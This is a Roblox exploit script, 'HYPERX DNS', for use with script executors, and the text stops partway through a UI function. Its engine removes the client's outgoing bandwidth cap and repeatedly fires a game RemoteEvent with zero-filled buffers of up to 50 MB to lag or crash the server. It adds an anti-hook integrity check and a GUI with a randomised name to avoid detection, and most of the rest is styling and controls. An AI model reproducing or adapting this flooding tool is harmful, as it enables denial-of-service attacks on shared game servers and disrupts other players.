-- ============================================================
-- HYPERX DNS — DNS LAGGER (Evade DNS Engine logic)
-- kidIndex 807 / BaseRemoteEvent · chunking · jitter · MaxRate
-- Power/Delay step 0.01 · S lock hides values · gray glass UI
-- clean layout · hover/press fx · ripples · stagger entrance
-- ============================================================

local Players           = game:GetService("Players")
local UserInputService  = game:GetService("UserInputService")
local RunService        = game:GetService("RunService")
local HttpService       = game:GetService("HttpService")
local TweenService      = game:GetService("TweenService")
local SoundService      = game:GetService("SoundService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")

-- ============================================================
-- INTEGRITY GATE
-- ============================================================
local function integrityCheck()
	local isfh = isfunctionhooked
	if type(isfh) ~= "function" and type(syn) == "table" then isfh = syn.isfunctionhooked end
	local isCC = iscclosure

	local watched = {}
	local function add(fn) if type(fn) == "function" then watched[#watched + 1] = fn end end
	add(loadstring)
	add(Instance.new)
	add(game.GetService)
	add(game.FindFirstChild)
	local okRe, re = pcall(Instance.new, "RemoteEvent")
	if okRe and typeof(re) == "Instance" then
		add(re.FireServer)
		pcall(function() re:Destroy() end)
	end

	if type(isfh) == "function" then
		for _, fn in ipairs(watched) do
			local ok, hooked = pcall(isfh, fn)
			if ok and hooked == true then return false end
		end
	end

	if type(isCC) == "function" then
		local natives = { Instance.new, game.GetService, game.FindFirstChild }
		local okRe2, re2 = pcall(Instance.new, "RemoteEvent")
		if okRe2 and typeof(re2) == "Instance" then
			natives[#natives + 1] = re2.FireServer
			pcall(function() re2:Destroy() end)
		end
		for _, fn in ipairs(natives) do
			if type(fn) == "function" then
				local ok, isC = pcall(isCC, fn)
				if ok and isC == false then return false end
			end
		end
	end

	if type(getrawmetatable) == "function" and type(isCC) == "function" then
		local okMt, mt = pcall(getrawmetatable, game)
		if okMt and type(mt) == "table" then
			local nc = rawget(mt, "__namecall")
			if type(nc) == "function" then
				local okC, isC = pcall(isCC, nc)
				if okC and isC == false then return false end
			end
		end
	end

	return true
end
if not integrityCheck() then return end

local LocalPlayer = Players.LocalPlayer
local playerGui   = LocalPlayer:WaitForChild("PlayerGui")

local function randName()
	local alpha = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"
	local t = {}
	for i = 1, 12 do
		local k = math.random(1, #alpha)
		t[i] = string.sub(alpha, k, k)
	end
	return table.concat(t)
end

local function hostGui()
	local ok, h = pcall(function() return gethui() end)
	if ok and typeof(h) == "Instance" then return h end
	return playerGui
end

local ENV = (type(getgenv) == "function") and getgenv() or _G
do
	local prev = ENV.__vyro_gui
	if typeof(prev) == "Instance" then pcall(function() prev:Destroy() end) end
end

pcall(function()
	game:GetService("NetworkClient"):SetOutgoingKBPSLimit(math.huge)
end)

-- ============================================================
-- EVADE DNS ENGINE (kidIndex 807 + BaseRemoteEvent)
-- ============================================================
local MAX_CHUNK = 1048576

local function splitPower(n)
	n = math.max(1, math.floor(tonumber(n) or 1))
	if n <= MAX_CHUNK then return { n } end
	local out = {}
	local rem = n
	while rem > 0 do
		local c = math.min(rem, MAX_CHUNK)
		table.insert(out, c)
		rem -= c
	end
	return out
end

local Engine = {}
Engine.running      = false
Engine.thread       = nil
Engine.remote       = nil
Engine.resolving    = false
Engine.hooked       = false
Engine.fires        = 0
Engine.errors       = 0
Engine.lastError    = nil
Engine.lastResponse = nil
Engine.lastResponseAt = 0
Engine.power        = 4200000
Engine.delay        = 0.045
Engine.chunk        = true
Engine.jitter       = true
Engine.startTime    = 0
Engine.kidIndex     = 807
Engine.maxRate      = 25
Engine.cframeWalk   = false

local DELAY_MIN, DELAY_MAX = 0.001, 10
local POWER_MIN, POWER_MAX = 100000, 50000000

local function resolveRemote()
	local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
	if not pkgs then return nil end
	local net = pkgs:WaitForChild("Net", 5)
	if not net then return nil end
	local kids = net:GetChildren()
	local k = kids[Engine.kidIndex]
	if k and k:IsA("BaseRemoteEvent") then
		return k
	end
	return nil
end

local function hookResponse(remote)
	if Engine.hooked or not remote then return end
	Engine.hooked = true
	pcall(function()
		remote.OnClientEvent:Connect(function(...)
			local n = select("#", ...)
			local args = {...}
			local types = {}
			for i = 1, math.min(n, 4) do
				types[i] = typeof(args[i])
			end
			Engine.lastResponse = string.format("n=%d [%s]", n, table.concat(types, ","))
			Engine.lastResponseAt = os.clock()
		end)
	end)
end

local function tryResolveAsync()
	if Engine.resolving or Engine.remote then return end
	Engine.resolving = true
	task.spawn(function()
		local ok, r = pcall(resolveRemote)
		if ok and r then
			Engine.remote = r
			hookResponse(r)
		end
		Engine.resolving = false
	end)
end

local function buildBuffer(n)
	local ok, b = pcall(function() return buffer.create(n) end)
	if ok and b then return b end
	return string.rep("\0", n)
end

function Engine.firesPerCycle()
	if not Engine.chunk then return 1 end
	return #splitPower(Engine.power)
end

function Engine.effectiveDelay()
	local d = Engine.delay
	if d < 0 then d = 0 end
	if Engine.jitter then
		d = d * (0.5 + math.random())
	end
	local fpc = Engine.firesPerCycle()
	local minDelay = fpc / math.max(Engine.maxRate, 1)
	if d < minDelay then d = minDelay end
	return d
end

function Engine.effectiveRate()
	local fpc = Engine.firesPerCycle()
	local d = math.max(Engine.delay, fpc / math.max(Engine.maxRate, 1))
	if d <= 0 then return 0 end
	return fpc / d
end

function Engine.fireCycle()
	if not Engine.remote then
		Engine.lastError = "no remote"
		return false
	end

	local chunks = Engine.chunk and splitPower(Engine.power) or { Engine.power }
	local allOk = true
	for _, size in ipairs(chunks) do
		local payload = buildBuffer(size)
		local ok, err = pcall(function()
			Engine.remote:FireServer(payload)
		end)
		if ok then
			Engine.fires += 1
			Engine.lastError = nil
		else
			Engine.errors += 1
			Engine.lastError = tostring(err)
			allOk = false
		end
	end
	return allOk
end

function Engine.setPower(bytes)
	bytes = math.clamp(math.floor(tonumber(bytes) or Engine.power), POWER_MIN, POWER_MAX)
	Engine.power = bytes
end

function Engine.setDelay(sec)
	sec = math.clamp(tonumber(sec) or Engine.delay, DELAY_MIN, DELAY_MAX)
	Engine.delay = sec
end

function Engine.setKid(n)
	Engine.kidIndex = math.max(1, math.floor(tonumber(n) or 807))
	Engine.remote = nil
	Engine.hooked = false
end

function Engine.setChunk(v) Engine.chunk = v and true or false end
function Engine.setJitter(v) Engine.jitter = v and true or false end
function Engine.setRate(n) Engine.maxRate = math.max(1, tonumber(n) or 25) end

function Engine.start()
	if Engine.running then return end
	Engine.running = true
	Engine.fires = 0
	Engine.errors = 0
	Engine.startTime = os.clock()
	tryResolveAsync()
	Engine.thread = task.spawn(function()
		while Engine.running do
			if Engine.remote then
				pcall(Engine.fireCycle)
				local d = Engine.effectiveDelay()
				if d > 0 then
					task.wait(d)
				else
					RunService.Heartbeat:Wait()
				end
			else
				tryResolveAsync()
				task.wait(0.2)
			end
		end
	end)
end

function Engine.stop()
	Engine.running = false
	if Engine.thread then
		pcall(task.cancel, Engine.thread)
		Engine.thread = nil
	end
end

-- ============================================================
-- UI (gray · clean · animated)
-- ============================================================
local C = {
	Bg    = Color3.fromRGB(17, 17, 19),
	Card  = Color3.fromRGB(25, 25, 28),
	Card2 = Color3.fromRGB(38, 38, 43),
	Inner = Color3.fromRGB(15, 15, 17),
	Hover = Color3.fromRGB(50, 50, 56),
	Line  = Color3.fromRGB(62, 62, 70),
	Sub   = Color3.fromRGB(148, 148, 156),
	Text  = Color3.fromRGB(222, 222, 227),
	White = Color3.fromRGB(240, 240, 243),
	Black = Color3.fromRGB(12, 12, 14),
	Dim   = Color3.fromRGB(120, 120, 128),
	Err   = Color3.fromRGB(216, 100, 100),
}

local FONT   = Enum.Font.GothamMedium
local FONT_B = Enum.Font.GothamBold
local FONT_K = Enum.Font.GothamBlack

local function new(class, props, kids)
	local o = Instance.new(class)
	for k, v in pairs(props or {}) do o[k] = v end
	for _, c in ipairs(kids or {}) do c.Parent = o end
	return o
end
local function tween(o, t, props, style, dir)
	local tw = TweenService:Create(o, TweenInfo.new(t, style or Enum.EasingStyle.Quad, dir or Enum.EasingDirection.Out), props)
	tw:Play()
	return tw
end
local function corner(r) return new("UICorner", { CornerRadius = UDim.new(0, r) }) end
local function stroke(col, tr, th)
	return new("UIStroke", { Color = col, Transparency = tr or 0, Thickness = th or 1, ApplyStrokeMode = Enum.ApplyStrokeMode.Border })
end
local function label(props)
	props.BackgroundTransparency = 1
	props.Font = props.Font or FONT
	props.TextSize = props.TextSize or 12
	props.TextColor3 = props.TextColor3 or C.Text
	props.TextXAlignment = props.TextXAlignment or Enum.TextXAlignment.Left
	return new("TextLabel", props)
end
local function liftColor(c, amt)
	amt = amt or 14
	return Color3.new(
		math.clamp(c.R + amt / 255, 0, 1),
		math.clamp(c.G + amt / 255, 0, 1),
		math.clamp(c.B + amt / 255, 0, 1)
	)
end
local function hover(btn, base)
	if base then btn:SetAttribute("hoverBase", base) end
	btn.MouseEnter:Connect(function()
		local b = btn:GetAttribute("hoverBase") or btn.BackgroundColor3
		btn:SetAttribute("hoverBase", b)
		tween(btn, 0.12, { BackgroundColor3 = liftColor(b, 16) })
	end)
	btn.MouseLeave:Connect(function()
		local b = btn:GetAttribute("hoverBase")
		if b then tween(btn, 0.18, { BackgroundColor3 = b }) end
	end)
end
local function pop(btn)
	local s = btn:FindFirstChildOfClass("UIScale")
	if not s then
		s = new("UIScale", { Parent = btn })
	end
	tween(s, 0.07, { Scale = 0.93 })
	task.delay(0.09, function()
		if s.Parent then tween(s, 0.2, { Scale = 1 }, Enum.EasingStyle.Back) end
	end)
end
local function ripple(btn)
	if not btn:IsA("TextButton") and not btn:IsA("ImageButton") then return end
	local sz = btn.AbsoluteSize
	if sz.X < 4 or sz.Y < 4 then return end
	btn.ClipsDescendants = true
	local d = math.max(sz.X, sz.Y) * 2.2
	local f = new("Frame", {
		AnchorPoint = Vector2.new(0.5, 0.5),
		Position = UDim2.new(0.5, 0, 0.5, 0),
		Size = UDim2.fromOffset(0, 0),
		BackgroundColor3 = C.White,
		BackgroundTransparency = 0.86,
		BorderSizePixel = 0,
		ZIndex = 8,
		Parent = btn,
	}, { corner(math.floor(d / 2)) })
	tween(f, 0.4, { Size = UDim2.fromOffset(d, d), BackgroundTransparency = 1 })
	task.delay(0.42, function() pcall(function() f:Destroy() end) end)
end
local function flash(box)
	local st = box:FindFirstChildOfClass("UIStroke")
	if not st then return end
	st.Color = C.White
	st.Transparency = 0
	tween(st, 0.45, { Transparency = 0.2, Color = C.Line })
end
local function focusGlow(box)
	local st = box:FindFirstChildOfClass("UIStroke")
	if not st then return end
	box.Focused:Connect(function()
		tween(st, 0.15, { Color = C.White, Transparency = 0 })
	end)
	box.FocusLost:Connect(function()
		tween(st, 0.3, { Color = C.Line, Transparency = 0.2 })
	end)
end
local function setAlpha(obj, v)
	if obj:IsA("CanvasGroup") then
		pcall(function() obj.GroupTransparency = v end)
	else
		pcall(function() obj.BackgroundTransparency = v end)
	end
end
local function fadeAlpha(obj, t, v)
	if obj:IsA("CanvasGroup") then
		pcall(function() return tween(obj, t, { GroupTransparency = v }) end)
	else
		pcall(function() return tween(obj, t, { BackgroundTransparency = v }) end)
	end
end
local function makeGradient(parent)
	return new("UIGradient", {
		Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0.00, Color3.fromRGB(244, 244, 247)),
			ColorSequenceKeypoint.new(0.45, Color3.fromRGB(198, 198, 205)),
			ColorSequenceKeypoint.new(0.55, Color3.fromRGB(198, 198, 205)),
			ColorSequenceKeypoint.new(1.00, Color3.fromRGB(244, 244, 247)),
		}),
		Offset = Vector2.new(-1.2, 0),
		Enabled = true,
		Parent = parent,
	})
end

local KEYNAMES = {
	LeftShift = "L-Shift", RightShift = "R-Shift", LeftControl = "L-Ctrl", RightControl = "R-Ctrl",
	LeftAlt = "L-Alt", RightAlt = "R-Alt", Return = "Enter", Backspace = "Bksp", Space = "Space",
	CapsLock = "Caps", Tab = "Tab",
	ButtonA = "A", ButtonB = "B", ButtonX = "X", ButtonY = "Y",
	ButtonL1 = "LB", ButtonR1 = "RB", ButtonL2 = "LT", ButtonR2 = "RT",
	ButtonSelect = "Back", ButtonStart = "Start",
	DPadUp = "D-Up", DPadDown = "D-Down", DPadLeft = "D-Left", DPadRight = "D-Right",
	ButtonL3 = "LS", ButtonR3 = "RS",
	Thumbstick1 = "LS", Thumbstick2 = "RS",
}
local function prettyKey(name)
	if not name then return "?" end
	return KEYNAMES[name] or name
end

local sfxFolder = new("Folder", { Name = "HyperXDNS_SFX", Parent = SoundService })
local function makeSfx(name, id, vol, pitch)
	return new("Sound", {
		Name = name, SoundId = "rbxassetid://" .. tostring(id),
		Volume = vol or 0.5, PlaybackSpeed = pitch or 1, Parent = sfxFolder,
	})
end
local SFX = {
	Click   = makeSfx("Click",   9114282417, 0.35, 1.0),
	Start   = makeSfx("Start",   9114300981, 0.55, 0.9),
	Stop    = makeSfx("Stop",    9114303932, 0.45, 0.75),
	Toggle  = makeSfx("Toggle",  9114307441, 0.40, 1.2),
	Keybind = makeSfx("Keybind", 9114310303, 0.40, 1.6),
	Error   = makeSfx("Error",   9114316718, 0.40, 0.6),
}
local function playSfx(name)
	local s = SFX[name]
	if not s then return end
	s:Stop()
	s:Play()
end

local FILE = "HyperXDNS_Config.json"
local cfg = {
	Key = "V",
	ControllerBind = "ButtonY",
	Power = 4200000,
	DnsDelay = 0.045,
	KidIndex = 807,
	Chunk = true,
	Jitter = true,
	MaxRate = 25,
	Studs = 8,
	WalkDelay = 0.1,
	Sounds = true,
	mainX = nil, mainY = nil,
	miniX = nil, miniY = nil,
	uiLocked = false,
}
pcall(function()
	if isfile and isfile(FILE) then
		local data = HttpService:JSONDecode(readfile(FILE))
		for k in pairs(cfg) do
			if data[k] ~= nil then cfg[k] = data[k] end
		end
	end
end)

Engine.power    = math.clamp(math.floor(cfg.Power), POWER_MIN, POWER_MAX)
Engine.delay    = math.clamp(cfg.DnsDelay, DELAY_MIN, DELAY_MAX)
Engine.kidIndex = 807
Engine.chunk    = cfg.Chunk and true or false
Engine.jitter   = cfg.Jitter and true or false
Engine.maxRate  = math.max(1, tonumber(cfg.MaxRate) or 25)

local saveToken = 0
local function saveNow()
	pcall(function()
		if writefile then writefile(FILE, HttpService:JSONEncode(cfg)) end
	end)
end
local function save()
	saveToken += 1
	local token = saveToken
	task.delay(0.25, function()
		if token ~= saveToken then return end
		saveNow()
	end)
end

task.spawn(function()
	while true do
		task.wait(5)
		saveNow()
	end
end)

pcall(function()
	local bind = game.BindToClose
	if bind then bind(game, function() saveNow() end) end
end)

local gui = new("ScreenGui", {
	Name = randName(),
	ResetOnSpawn = false,
	IgnoreGuiInset = true,
	ZIndexBehavior = Enum.ZIndexBehavior.Sibling,
	DisplayOrder = 999,
	Parent = hostGui(),
})
ENV.__vyro_gui = gui

local function bindTap(btn, fn)
	btn.Active = true
	btn.Selectable = true
	local touchStart, touchInput
	local function fire()
		local now = os.clock()
		if now - (btn:GetAttribute("lastTap") or 0) < 0.22 then return end
		btn:SetAttribute("lastTap", now)
		pop(btn)
		ripple(btn)
		fn()
	end
	btn.InputBegan:Connect(function(input)
		if input.UserInputType == Enum.UserInputType.Touch then
			touchStart = input.Position
			touchInput = input
		end
	end)
	btn.InputChanged:Connect(function(input)
		if not touchStart or input ~= touchInput then return end
		if (input.Position - touchStart).Magnitude > 8 then touchStart, touchInput = nil, nil end
	end)
	btn.InputEnded:Connect(function(input)
		if input.UserInputType ~= Enum.UserInputType.Touch then return end
		if not touchStart or input ~= touchInput then touchStart, touchInput = nil, nil return end
		local d = (input.Position - touchStart).Magnitude
		touchStart, touchInput = nil, nil
		if d <= 8 then fire() end
	end)
	btn.MouseButton1Click:Connect(fire)
end

local dragTargets = {}
local dragging, dragInfo, dragInput

local function registerDrag(frame, handle, saveX, saveY)
	table.insert(dragTargets, {frame = frame, handle = handle, saveX = saveX, saveY = saveY})
end
local function pointInGui(guiObj, pos)
	if not guiObj or not guiObj.Visible then return false end
	local abs, size = guiObj.AbsolutePosition, guiObj.AbsoluteSize
	return pos.X >= abs.X and pos.X <= abs.X + size.X and pos.Y >= abs.Y and pos.Y <= abs.Y + size.Y
end
local function stopDrag()
	if dragInfo and dragInfo.target then
		local t = dragInfo.target
		if t.saveX then cfg[t.saveX] = t.frame.Position.X.Offset end
		if t.saveY then cfg[t.saveY] = t.frame.Position.Y.Offset end
		save()
	end
	dragging, dragInfo, dragInput = false, nil, nil
end

UserInputService.InputBegan:Connect(function(input)
	if input.UserInputType ~= Enum.UserInputType.MouseButton1 and input.UserInputType ~= Enum.UserInputType.Touch then return end
	if dragging or cfg.uiLocked then return end
	local objs = playerGui:GetGuiObjectsAtPosition(input.Position.X, input.Position.Y)
	for _, obj in ipairs(objs) do
		if obj:IsA("TextButton") or obj:IsA("ImageButton") or obj:IsA("TextBox") then return end
	end
	local pos = input.Position
	for i = #dragTargets, 1, -1 do
		local t = dragTargets[i]
		if pointInGui(t.handle, pos) then
			dragging = true
			dragInput = input
			dragInfo = { target = t, startPos = pos, startFrame = t.frame.Position }
			input.Changed:Connect(function()
				if input.UserInputState == Enum.UserInputState.End then stopDrag() end
			end)
			return
		end
	end
end)
UserInputService.InputChanged:Connect(function(input)
	if not dragging or not dragInfo then return end
	if input.UserInputType ~= Enum.UserInputType.MouseMovement and input.UserInputType ~= Enum.UserInputType.Touch then return end
	local d = input.Position - dragInfo.startPos
	local f, sp = dragInfo.target.frame, dragInfo.startFrame
	f.Position = UDim2.new(sp.X.Scale, sp.X.Offset + d.X, sp.Y.Scale, sp.Y.Offset + d.Y)
end)
UserInputService.InputEnded:Connect(function(input)
	if dragging and input == dragInput then stopDrag() end
end)

-- ── Full window ──
local W, H = 276, 424
local main = new("CanvasGroup", {
	Name = "Main",
	Size = UDim2.fromOffset(W, H),
	BackgroundColor3 = C.Bg,
	BorderSizePixel = 0,
	ClipsDescendants = true,
	GroupTransparency = 1,
	Parent = gui,
}, { corner(14) })
local mainScale = new("UIScale", { Parent = main })
stroke(C.Line, 0.25, 1.2).Parent = main
new("UIGradient", {
	Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(214, 214, 220)),
	}),
	Rotation = 90,
	Parent = main,
})

do
	local cam = workspace.CurrentCamera
	local vs = cam and cam.ViewportSize or Vector2.new(800, 600)
	local isMobile = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
	local useSaved = cfg.mainX and cfg.mainY and not isMobile
		and cfg.mainX > -50 and cfg.mainY > -50
		and cfg.mainX < vs.X - 40 and cfg.mainY < vs.Y - 40
	if useSaved then
		main.Position = UDim2.fromOffset(cfg.mainX, cfg.mainY)
	else
		main.Position = UDim2.new(0.5, -W/2, 0.5, -H/2)
	end
end

local header = new("Frame", {
	Size = UDim2.new(1, 0, 0, 46),
	BackgroundTransparency = 1,
	Active = true,
	Parent = main,
})

local title = label({
	Text = 'HYPERX <font color="#94949c">DNS</font>',
	RichText = true,
	Font = FONT_K,
	TextSize = 20,
	TextColor3 = C.White,
	Position = UDim2.fromOffset(14, 0),
	Size = UDim2.new(1, -200, 1, 0),
	Parent = header,
})

local statusDot = new("Frame", {
	Size = UDim2.fromOffset(8, 8),
	Position = UDim2.new(1, -104, 0.5, -4),
	BackgroundColor3 = C.Dim,
	BackgroundTransparency = 0.25,
	BorderSizePixel = 0,
	Parent = header,
}, { corner(4) })

local lockBtn = new("TextButton", {
	Size = UDim2.fromOffset(34, 28),
	Position = UDim2.new(1, -84, 0.5, -14),
	BackgroundColor3 = C.Card2,
	BorderSizePixel = 0,
	Text = "S",
	Font = FONT_K,
	TextSize = 13,
	TextColor3 = C.White,
	AutoButtonColor = false,
	Parent = header,
}, { corner(8) })
stroke(C.Line, 0.3, 1).Parent = lockBtn

local minBtn = new("TextButton", {
	Size = UDim2.fromOffset(28, 28),
	Position = UDim2.new(1, -42, 0.5, -14),
	BackgroundColor3 = C.Card2,
	BorderSizePixel = 0,
	Text = "−",
	Font = FONT_K,
	TextSize = 16,
	TextColor3 = C.White,
	AutoButtonColor = false,
	Parent = header,
}, { corner(8) })
stroke(C.Line, 0.3, 1).Parent = minBtn

new("Frame", {
	Size = UDim2.new(1, -24, 0, 1),
	Position = UDim2.fromOffset(12, 46),
	BackgroundColor3 = C.Line,
	BackgroundTransparency = 0.5,
	BorderSizePixel = 0,
	Parent = main,
})

registerDrag(main, header, "mainX", "mainY")

local function card(y, h)
	local f = new("CanvasGroup", {
		Size = UDim2.new(1, -24, 0, h),
		Position = UDim2.fromOffset(12, y),
		BackgroundColor3 = C.Card,
		BorderSizePixel = 0,
		ClipsDescendants = false,
		GroupTransparency = 1,
		Parent = main,
	}, { corner(11) })
	stroke(C.Line, 0.35, 1).Parent = f
	return f
end

local function stepperCard(y, titleText, valueText)
	local c = card(y, 64)
	label({
		Text = titleText, Font = FONT_B, TextSize = 10, TextColor3 = C.Sub,
		Position = UDim2.fromOffset(12, 8), Size = UDim2.new(1, -24, 0, 12), Parent = c,
	})
	local row = new("Frame", {
		Size = UDim2.new(1, -20, 0, 32), Position = UDim2.fromOffset(10, 26),
		BackgroundTransparency = 1, Parent = c,
	})
	local minus = new("TextButton", {
		Size = UDim2.fromOffset(34, 32), BackgroundColor3 = C.Inner, BorderSizePixel = 0,
		Text = "−", Font = FONT_K, TextSize = 18, TextColor3 = C.Text,
		AutoButtonColor = false, Parent = row,
	}, { corner(8) })
	stroke(C.Line, 0.3, 1).Parent = minus
	local plus = new("TextButton", {
		Size = UDim2.fromOffset(34, 32), Position = UDim2.new(1, -34, 0, 0),
		BackgroundColor3 = C.Inner, BorderSizePixel = 0, Text = "+",
		Font = FONT_K, TextSize = 18, TextColor3 = C.Text, AutoButtonColor = false, Parent = row,
	}, { corner(8) })
	stroke(C.Line, 0.3, 1).Parent = plus
	local box = new("TextBox", {
		Size = UDim2.new(1, -80, 1, 0), Position = UDim2.fromOffset(40, 0),
		BackgroundColor3 = C.Inner, BorderSizePixel = 0, Text = valueText,
		Font = FONT_K, TextSize = 15, TextColor3 = C.White,
		TextXAlignment = Enum.TextXAlignment.Center, ClearTextOnFocus = false, Parent = row,
	}, { corner(8) })
	stroke(C.Line, 0.2, 1).Parent = box
	return c, box, minus, plus
end

local function fmtPower(v)
	return string.format("%.2f", (tonumber(v) or 0) / 1000000)
end
local function fmtDelay(v) return string.format("%.3f", tonumber(v) or 0) end
local function parsePowerDisplay(s)
	local m = tonumber((tostring(s):gsub("[^%d%.]", "")))
	if not m or m <= 0 then return nil end
	return math.clamp(math.floor(m * 1000000 + 0.5), POWER_MIN, POWER_MAX)
end

local powerCard, powerBox, powerMinus, powerPlus =
	stepperCard(54, "DNS POWER (MB)", fmtPower(cfg.Power))
local delayCard, delayBox, delayMinus, delayPlus =
	stepperCard(126, "DNS DELAY", fmtDelay(cfg.DnsDelay))

local keyCard = card(198, 56)
label({
	Text = "KEYBIND · GAMEPAD", Font = FONT_B, TextSize = 10, TextColor3 = C.Sub,
	Position = UDim2.fromOffset(12, 8), Size = UDim2.new(1, -24, 0, 12), Parent = keyCard,
})
local keyBtn = new("TextButton", {
	Size = UDim2.new(0.5, -15, 0, 24), Position = UDim2.fromOffset(10, 26),
	BackgroundColor3 = C.Inner, BorderSizePixel = 0, Text = prettyKey(cfg.Key),
	Font = FONT_B, TextSize = 12, TextColor3 = C.White, AutoButtonColor = false, Parent = keyCard,
}, { corner(7) })
stroke(C.Line, 0.3, 1).Parent = keyBtn
local padBtn = new("TextButton", {
	Size = UDim2.new(0.5, -15, 0, 24), Position = UDim2.new(0.5, 5, 0, 26),
	BackgroundColor3 = C.Inner, BorderSizePixel = 0, Text = prettyKey(cfg.ControllerBind),
	Font = FONT_B, TextSize = 12, TextColor3 = C.White, AutoButtonColor = false, Parent = keyCard,
}, { corner(7) })
stroke(C.Line, 0.3, 1).Parent = padBtn

local startWrap = new("CanvasGroup", {
	Size = UDim2.new(1, -24, 0, 42),
	Position = UDim2.fromOffset(12, 262),
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	GroupTransparency = 1,
	Parent = main,
})
local startBtn = new("TextButton", {
	Size = UDim2.new(1, 0, 1, 0),
	BackgroundColor3 = C.White,
	BorderSizePixel = 0,
	Text = "START",
	Font = FONT_K,
	TextSize = 16,
	TextColor3 = C.Black,
	AutoButtonColor = false,
	ClipsDescendants = true,
	Parent = startWrap,
}, { corner(10) })
local startStroke = stroke(C.White, 0.4, 1.2)
startStroke.Parent = startBtn
local startGrad = makeGradient(startBtn)

local walkCard = card(312, 100)
label({
	Text = "CFRAME WALK", Font = FONT_B, TextSize = 10, TextColor3 = C.Sub,
	Position = UDim2.fromOffset(12, 8), Size = UDim2.new(1, -24, 0, 12), Parent = walkCard,
})

local function fieldRow(y, text, value)
	local row = new("Frame", {
		Size = UDim2.new(1, -108, 0, 26), Position = UDim2.fromOffset(12, y),
		BackgroundTransparency = 1, Parent = walkCard,
	})
	label({ Text = text, Font = FONT, TextSize = 11, TextColor3 = C.Sub,
		Size = UDim2.new(0, 44, 1, 0), Parent = row })
	local box = new("TextBox", {
		Size = UDim2.fromOffset(62, 26), Position = UDim2.fromOffset(50, 0),
		BackgroundColor3 = C.Inner, BorderSizePixel = 0, Text = value,
		Font = FONT_B, TextSize = 12, TextColor3 = C.White,
		TextXAlignment = Enum.TextXAlignment.Center, ClearTextOnFocus = false, Parent = row,
	}, { corner(7) })
	stroke(C.Line, 0.2, 1).Parent = box
	return box
end
local studsBox = fieldRow(28, "studs", tostring(cfg.Studs or 8))
local walkDelayBox = fieldRow(58, "delay", string.format("%.1f", cfg.WalkDelay or 0.1))

local walkBtn = new("TextButton", {
	Size = UDim2.fromOffset(78, 44), Position = UDim2.new(1, -90, 0.5, -22),
	BackgroundColor3 = C.Card2, BorderSizePixel = 0, Text = "WALK",
	Font = FONT_K, TextSize = 13, TextColor3 = C.Text, AutoButtonColor = false,
	ClipsDescendants = true, Parent = walkCard,
}, { corner(10) })
local walkStroke = stroke(C.Line, 0.3, 1)
walkStroke.Parent = walkBtn

focusGlow(powerBox)
focusGlow(delayBox)
focusGlow(studsBox)
focusGlow(walkDelayBox)

-- ============================================================
-- MINI BAR
-- ============================================================
local MINI_W, MINI_H = 276, 96
local mini = new("CanvasGroup", {
	Name = "Mini",
	Size = UDim2.fromOffset(MINI_W, MINI_H),
	BackgroundColor3 = C.Bg,
	BackgroundTransparency = 1,
	BorderSizePixel = 0,
	Visible = false,
	Parent = gui,
})
local miniScale = new("UIScale", { Parent = mini })

local miniBody = new("Frame", {
	Size = UDim2.fromOffset(MINI_W, MINI_H),
	BackgroundColor3 = C.Card,
	BorderSizePixel = 0,
	Parent = mini,
}, { corner(12) })
local miniBodyStroke = stroke(C.Line, 0.25, 1.2)
miniBodyStroke.Parent = miniBody
new("UIGradient", {
	Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(214, 214, 220)),
	}),
	Rotation = 90,
	Parent = miniBody,
})

do
	local cam = workspace.CurrentCamera
	local vs = cam and cam.ViewportSize or Vector2.new(800, 600)
	local isMobile = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
	local useSaved = cfg.miniX and cfg.miniY and not isMobile
		and cfg.miniX > -50 and cfg.miniY > -50
		and cfg.miniX < vs.X - 40 and cfg.miniY < vs.Y - 40
	if useSaved then
		mini.Position = UDim2.fromOffset(cfg.miniX, cfg.miniY)
	else
		mini.Position = UDim2.new(0.5, -MINI_W/2, 0, 80)
	end
end

local miniDrag = new("Frame", {
	Size = UDim2.new(1, 0, 0, 34),
	BackgroundTransparency = 1,
	Active = true,
	Parent = miniBody,
})

local miniTitle = label({
	Text = 'HYPERX <font color="#94949c">DNS</font>',
	RichText = true,
	Font = FONT_K,
	TextSize = 15,
	TextColor3 = C.White,
	Position = UDim2.fromOffset(14, 0),
	Size = UDim2.new(1, -120, 0, 34),
	TextYAlignment = Enum.TextYAlignment.Center,
	Parent = miniBody,
})

local miniDot = new("Frame", {
	Size = UDim2.fromOffset(8, 8),
	Position = UDim2.new(1, -60, 0, 13),
	BackgroundColor3 = C.Dim,
	BackgroundTransparency = 0.25,
	BorderSizePixel = 0,
	Parent = miniBody,
}, { corner(4) })

local miniRestore = new("TextButton", {
	Size = UDim2.fromOffset(28, 28),
	Position = UDim2.new(1, -40, 0, 3),
	BackgroundColor3 = C.Card2,
	BorderSizePixel = 0,
	Text = "+",
	Font = FONT_K,
	TextSize = 16,
	TextColor3 = C.White,
	AutoButtonColor = false,
	ZIndex = 10,
	Parent = miniBody,
}, { corner(8) })
stroke(C.Line, 0.3, 1).Parent = miniRestore

local miniStart = new("TextButton", {
	Size = UDim2.new(1, -20, 0, 44),
	Position = UDim2.new(0, 10, 0, 42),
	BackgroundColor3 = C.White,
	BorderSizePixel = 0,
	Text = "ACTIVATE",
	Font = FONT_K,
	TextSize = 17,
	TextColor3 = C.Black,
	AutoButtonColor = false,
	ClipsDescendants = true,
	ZIndex = 5,
	Parent = miniBody,
}, { corner(10) })
local miniStartStroke = stroke(C.White, 0.25, 1.4)
miniStartStroke.Parent = miniStart
local miniGrad = makeGradient(miniStart)

registerDrag(mini, miniDrag, "miniX", "miniY")

-- ── state ──
local active = false
local listening = false
local listeningPad = false
local listenToken = 0

local secretBoxes = { powerBox, delayBox, studsBox, walkDelayBox }
local secretKeyLabels = { keyBtn, padBtn }
local savedBoxTexts = {}
local savedKeyTexts = {}

local function applySecretVisibility()
	local on = cfg.uiLocked
	for _, box in ipairs(secretBoxes) do
		if on then
			if savedBoxTexts[box] == nil then savedBoxTexts[box] = box.Text end
			box.Text = ""
		else
